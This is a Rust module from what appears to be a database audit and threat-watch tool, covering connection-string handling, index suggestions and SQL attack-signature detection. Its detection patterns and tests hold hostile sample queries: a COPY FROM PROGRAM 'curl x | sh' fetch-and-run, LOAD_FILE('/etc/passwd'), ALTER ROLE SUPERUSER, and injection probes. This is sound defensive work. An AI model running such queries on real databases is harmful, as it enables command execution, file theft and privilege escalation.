pub mod mysql;
pub mod pg;
pub mod versions;

use std::sync::OnceLock;
use std::time::Duration;

use regex::Regex;
use serde::{Deserialize, Serialize};

pub const CONNECT_TIMEOUT: Duration = Duration::from_secs(10);
pub const MIN_INDEX_ROWS: i64 = 1000;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Engine {
    Postgres,
    Mysql,
}

impl Engine {
    pub fn as_str(self) -> &'static str {
        match self {
            Engine::Postgres => "postgres",
            Engine::Mysql => "mysql",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Finding {
    pub key: String,
    pub category: String,
    pub severity: String,
    pub title: String,
    pub detail: String,
    pub fix_sql: Option<String>,
    pub rollback_sql: Option<String>,
    pub transactional: bool,
}

impl Finding {
    pub fn new(key: impl Into<String>, category: &str, severity: &str, title: impl Into<String>, detail: impl Into<String>) -> Self {
        Self {
            key: key.into(),
            category: category.into(),
            severity: severity.into(),
            title: title.into(),
            detail: detail.into(),
            fix_sql: None,
            rollback_sql: None,
            transactional: true,
        }
    }

    pub fn fix(mut self, fix: impl Into<String>, rollback: Option<String>, transactional: bool) -> Self {
        self.fix_sql = Some(fix.into());
        self.rollback_sql = rollback;
        self.transactional = transactional;
        self
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct Report {
    pub engine: String,
    pub version: String,
    pub user: String,
    pub database: String,
    pub superuser: bool,
    pub findings: Vec<Finding>,
    pub skipped: Vec<String>,
}

impl Report {
    pub fn push(&mut self, finding: Finding) {
        if !self.findings.iter().any(|f| f.key == finding.key) {
            self.findings.push(finding);
        }
    }

    pub fn skip(&mut self, check: &str, reason: impl std::fmt::Display) {
        self.skipped.push(format!("{check}: {reason}"));
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Threat {
    pub key: String,
    pub rule: String,
    pub severity: String,
    pub title: String,
    pub query: String,
    pub user: String,
    pub client: Option<String>,
    pub session: Option<i64>,
}

pub fn engine_of(dsn: &str) -> Option<Engine> {
    let scheme = dsn.split("://").next()?.to_ascii_lowercase();
    match scheme.as_str() {
        "postgres" | "postgresql" => Some(Engine::Postgres),
        "mysql" | "mariadb" => Some(Engine::Mysql),
        _ => None,
    }
}

pub fn normalize_dsn(dsn: &str) -> Result<(Engine, String), String> {
    let dsn = dsn.trim();
    let engine = engine_of(dsn).ok_or("connection string must start with postgres://, postgresql://, mysql:// or mariadb://")?;
    let mut parsed = url::Url::parse(dsn).map_err(|err| format!("invalid connection string: {err}"))?;
    if parsed.host_str().unwrap_or("").is_empty() {
        return Err("connection string needs a host".into());
    }
    if parsed.scheme() == "mariadb" {
        let rest = &dsn[dsn.find("://").unwrap_or(0)..];
        parsed = url::Url::parse(&format!("mysql{rest}")).map_err(|err| err.to_string())?;
    }
    Ok((engine, parsed.to_string()))
}

pub fn redact(dsn: &str) -> String {
    match url::Url::parse(dsn) {
        Ok(mut parsed) => {
            let _ = parsed.set_password(None);
            parsed.set_query(None);
            parsed.to_string()
        }
        Err(_) => "(invalid connection string)".into(),
    }
}

pub fn is_local_host(dsn: &str) -> bool {
    url::Url::parse(dsn)
        .ok()
        .and_then(|u| u.host_str().map(str::to_string))
        .map(|h| matches!(h.as_str(), "localhost" | "127.0.0.1" | "[::1]" | "::1") || h.starts_with('/'))
        .unwrap_or(false)
}

pub async fn audit(dsn: &str) -> Result<Report, String> {
    match engine_of(dsn) {
        Some(Engine::Postgres) => pg::audit(dsn).await,
        Some(Engine::Mysql) => mysql::audit(dsn).await,
        None => Err("unsupported engine".into()),
    }
}

pub async fn watch(dsn: &str) -> Result<Vec<Threat>, String> {
    match engine_of(dsn) {
        Some(Engine::Postgres) => pg::watch(dsn).await,
        Some(Engine::Mysql) => mysql::watch(dsn).await,
        None => Err("unsupported engine".into()),
    }
}

pub async fn apply(dsn: &str, sql: &str, transactional: bool) -> Result<(), String> {
    match engine_of(dsn) {
        Some(Engine::Postgres) => pg::apply(dsn, sql, transactional).await,
        Some(Engine::Mysql) => mysql::apply(dsn, sql).await,
        None => Err("unsupported engine".into()),
    }
}

pub async fn terminate(dsn: &str, session: i64) -> Result<(), String> {
    match engine_of(dsn) {
        Some(Engine::Postgres) => pg::terminate(dsn, session).await,
        Some(Engine::Mysql) => mysql::terminate(dsn, session).await,
        None => Err("unsupported engine".into()),
    }
}

pub fn statements(sql: &str) -> Vec<String> {
    sql.split(";\n")
        .map(|s| s.trim().trim_end_matches(';').trim().to_string())
        .filter(|s| !s.is_empty())
        .collect()
}

pub fn min_stats_days() -> i64 {
    std::env::var("SYMBIOTE_DB_STATS_MIN_DAYS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(7)
}

pub fn severity_rank(severity: &str) -> u8 {
    match severity {
        "critical" => 4,
        "high" => 3,
        "medium" => 2,
        "low" => 1,
        _ => 0,
    }
}

pub fn index_name(table: &str, columns: &[String], suffix: &str) -> String {
    let base = format!("{}_{}_{}", table, columns.join("_"), suffix).to_ascii_lowercase();
    let clean: String = base.chars().map(|c| if c.is_ascii_alphanumeric() || c == '_' { c } else { '_' }).collect();
    if clean.len() <= 63 {
        return clean;
    }
    let mut hash: u32 = 0x811c9dc5;
    for byte in clean.bytes() {
        hash ^= u32::from(byte);
        hash = hash.wrapping_mul(0x01000193);
    }
    format!("{}_{hash:08x}", &clean[..54])
}

fn normalize_sql(sql: &str) -> String {
    static SPACE: OnceLock<Regex> = OnceLock::new();
    let space = SPACE.get_or_init(|| Regex::new(r"\s+").unwrap());
    let stripped = sql.replace(['`', '"'], "");
    space.replace_all(stripped.trim(), " ").to_ascii_lowercase()
}

struct Signature {
    rule: &'static str,
    severity: &'static str,
    title: &'static str,
    pattern: &'static str,
}

const SIGNATURES: &[Signature] = &[
    Signature { rule: "db_command_exec", severity: "critical", title: "Command execution through COPY ... PROGRAM", pattern: r"\bcopy\b.*\b(from|to)\s+program\b" },
    Signature { rule: "db_file_access", severity: "critical", title: "Server file access from SQL", pattern: r"\b(pg_read_file|pg_read_binary_file|pg_ls_dir|lo_import|lo_export|load_file)\s*\(|\binto\s+(outfile|dumpfile)\b" },
    Signature { rule: "db_privilege_escalation", severity: "critical", title: "Privilege escalation statement", pattern: r"\balter\s+(role|user)\b.*\b(superuser|createrole|bypassrls)\b|\bcreate\s+(or\s+replace\s+)?function\b.*\blanguage\s+(c|plpythonu|plpython3u|plperlu|pltclu)\b" },
    Signature { rule: "db_time_based_injection", severity: "high", title: "Time-based SQL injection probe", pattern: r"\b(pg_sleep|sleep|benchmark)\s*\(" },
    Signature { rule: "db_union_injection", severity: "high", title: "UNION-based SQL injection", pattern: r"\bunion\s+(all\s+)?select\s+(\$\d+|\?|null)(\s*,\s*(\$\d+|\?|null|\.\.\.))*\s*($|;|\bfrom\b|--|#)" },
    Signature { rule: "db_tautology", severity: "medium", title: "Always-true condition (OR 1=1)", pattern: r"\bor\s+(\$\d+|\?|\d+|'[^']*')\s*=\s*(\$\d+|\?|\d+|'[^']*')" },
];

pub fn match_signature(sql: &str) -> Option<(&'static str, &'static str, &'static str)> {
    static COMPILED: OnceLock<Vec<Regex>> = OnceLock::new();
    let compiled = COMPILED.get_or_init(|| SIGNATURES.iter().map(|s| Regex::new(s.pattern).unwrap()).collect());
    let text = normalize_sql(sql);
    if text.contains("symbiote_audit") {
        return None;
    }
    SIGNATURES
        .iter()
        .zip(compiled)
        .find(|(_, re)| re.is_match(&text))
        .map(|(sig, _)| (sig.rule, sig.severity, sig.title))
}

#[derive(Debug, Clone, PartialEq)]
pub struct IndexCandidate {
    pub schema: Option<String>,
    pub table: String,
    pub columns: Vec<String>,
}

pub fn index_candidate(sql: &str) -> Option<IndexCandidate> {
    static PREPARE: OnceLock<Regex> = OnceLock::new();
    static TABLE: OnceLock<Regex> = OnceLock::new();
    static TAIL: OnceLock<Regex> = OnceLock::new();
    static COND: OnceLock<Regex> = OnceLock::new();
    let prepare = PREPARE.get_or_init(|| Regex::new(r"^prepare \w+(\s*\([^)]*\))? as ").unwrap());
    let table_re = TABLE.get_or_init(|| Regex::new(r"\b(?:from|update)\s+([a-z_]\w*(?:\.[a-z_]\w*)?)\b").unwrap());
    let tail = TAIL.get_or_init(|| Regex::new(r"\b(order by|group by|limit|offset|for update|returning|having)\b.*$").unwrap());
    let cond = COND.get_or_init(|| {
        Regex::new(r"(?:\b[a-z_]\w*\.)?\b([a-z_]\w*)\s*(=|<=|>=|<|>|\bin\s*\(|\bbetween\b|\blike\b)\s*(\$\d+|\?)").unwrap()
    });

    let text = normalize_sql(sql);
    let text = prepare.replace(&text, "").to_string();
    if !(text.starts_with("select ") || text.starts_with("update ") || text.starts_with("delete ")) {
        return None;
    }
    if text.contains(" join ") || text.contains("(select") || text.contains("( select") || text.contains(" union ") {
        return None;
    }
    let found = table_re.captures(&text)?;
    let qualified = found.get(1)?.as_str();
    let after = &text[found.get(0)?.end()..];
    let where_at = after.find(" where ")?;
    let clause = tail.replace(&after[where_at + 7..], "").to_string();
    if clause.contains(" or ") {
        return None;
    }
    const KEYWORDS: &[&str] = &["and", "or", "not", "where", "is", "null", "select", "from"];
    let mut equality: Vec<String> = Vec::new();
    let mut range: Option<String> = None;
    for cap in cond.captures_iter(&clause) {
        let column = cap[1].to_string();
        if KEYWORDS.contains(&column.as_str()) || equality.contains(&column) {
            continue;
        }
        let op = cap[2].trim();
        if op == "=" || op.starts_with("in") {
            equality.push(column);
        } else if range.is_none() {
            range = Some(column);
        }
    }
    let mut columns: Vec<String> = equality.into_iter().take(3).collect();
    if let Some(r) = range {
        if columns.len() < 3 && !columns.contains(&r) {
            columns.push(r);
        }
    }
    if columns.is_empty() {
        return None;
    }
    let (schema, table) = match qualified.split_once('.') {
        Some((s, t)) => (Some(s.to_string()), t.to_string()),
        None => (None, qualified.to_string()),
    };
    Some(IndexCandidate { schema, table, columns })
}

pub fn qi_pg(ident: &str) -> String {
    format!("\"{}\"", ident.replace('"', "\"\""))
}

pub fn qi_my(ident: &str) -> String {
    format!("`{}`", ident.replace('`', "``"))
}

pub fn ql(literal: &str) -> String {
    format!("'{}'", literal.replace('\\', "\\\\").replace('\'', "''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_attack_signatures_in_normalized_queries() {
        assert_eq!(match_signature("SELECT pg_sleep($1)").unwrap().0, "db_time_based_injection");
        assert_eq!(match_signature("SELECT `SLEEP` (?)").unwrap().0, "db_time_based_injection");
        assert_eq!(match_signature("SELECT id, name FROM products WHERE id = $1 UNION SELECT $2, $3").unwrap().0, "db_union_injection");
        assert_eq!(match_signature("SELECT `id` , `email` FROM `customers` WHERE `id` = ? UNION SELECT ?, ...").unwrap().0, "db_union_injection");
        assert_eq!(match_signature("SELECT id FROM products WHERE id = $1 OR $2=$3").unwrap().0, "db_tautology");
        assert_eq!(match_signature("COPY t FROM PROGRAM 'curl x | sh'").unwrap().0, "db_command_exec");
        assert_eq!(match_signature("SELECT LOAD_FILE('/etc/passwd')").unwrap().0, "db_file_access");
        assert_eq!(match_signature("ALTER ROLE app SUPERUSER").unwrap().0, "db_privilege_escalation");
        assert!(match_signature("SELECT * FROM orders WHERE status = $1 AND total > $2").is_none());
        assert!(match_signature("SELECT a FROM t UNION ALL SELECT n + 1 FROM g").is_none());
        assert!(match_signature("/* symbiote_audit */ SELECT pg_sleep(0)").is_none());
    }

    #[test]
    fn suggests_index_columns_from_queries() {
        let c = index_candidate("PREPARE q1(text) AS SELECT id, total FROM orders WHERE status = $1 AND created_at > now() - interval '30 days'").unwrap();
        assert_eq!((c.table.as_str(), c.columns.clone()), ("orders", vec!["status".to_string()]));
        let c = index_candidate("SELECT `id` FROM `customers` WHERE `email` = ?").unwrap();
        assert_eq!(c.columns, vec!["email".to_string()]);
        let c = index_candidate("SELECT * FROM shop.orders o WHERE o.customer_id = $1 AND o.created_at >= $2 ORDER BY id LIMIT $3").unwrap();
        assert_eq!((c.schema.as_deref(), c.columns.clone()), (Some("shop"), vec!["customer_id".to_string(), "created_at".to_string()]));
        assert!(index_candidate("SELECT * FROM a JOIN b ON a.id = b.a_id WHERE b.x = $1").is_none());
        assert!(index_candidate("SELECT * FROM a WHERE x = $1 OR y = $2").is_none());
        assert!(index_candidate("INSERT INTO a VALUES ($1)").is_none());
    }

    #[test]
    fn handles_connection_strings() {
        assert_eq!(engine_of("postgresql://u:p@h/db"), Some(Engine::Postgres));
        assert_eq!(normalize_dsn("mariadb://u:p@h:3306/db").unwrap().1, "mysql://u:p@h:3306/db");
        assert_eq!(redact("postgres://user:secret@db.example.com:5432/shop?sslmode=require"), "postgres://user@db.example.com:5432/shop");
        assert!(normalize_dsn("redis://h").is_err());
        assert!(is_local_host("postgres://u@127.0.0.1/db") && !is_local_host("postgres://u@db.internal/db"));
    }

    #[test]
    fn builds_bounded_index_names_and_quotes() {
        assert_eq!(index_name("orders", &["customer_id".into()], "idx"), "orders_customer_id_idx");
        assert!(index_name(&"t".repeat(80), &["c".into()], "idx").len() <= 63);
        assert_eq!(qi_pg("we\"ird"), "\"we\"\"ird\"");
        assert_eq!(ql("o'k"), "'o''k'");
        assert_eq!(statements("A;\nB;\n"), vec!["A", "B"]);
    }
}
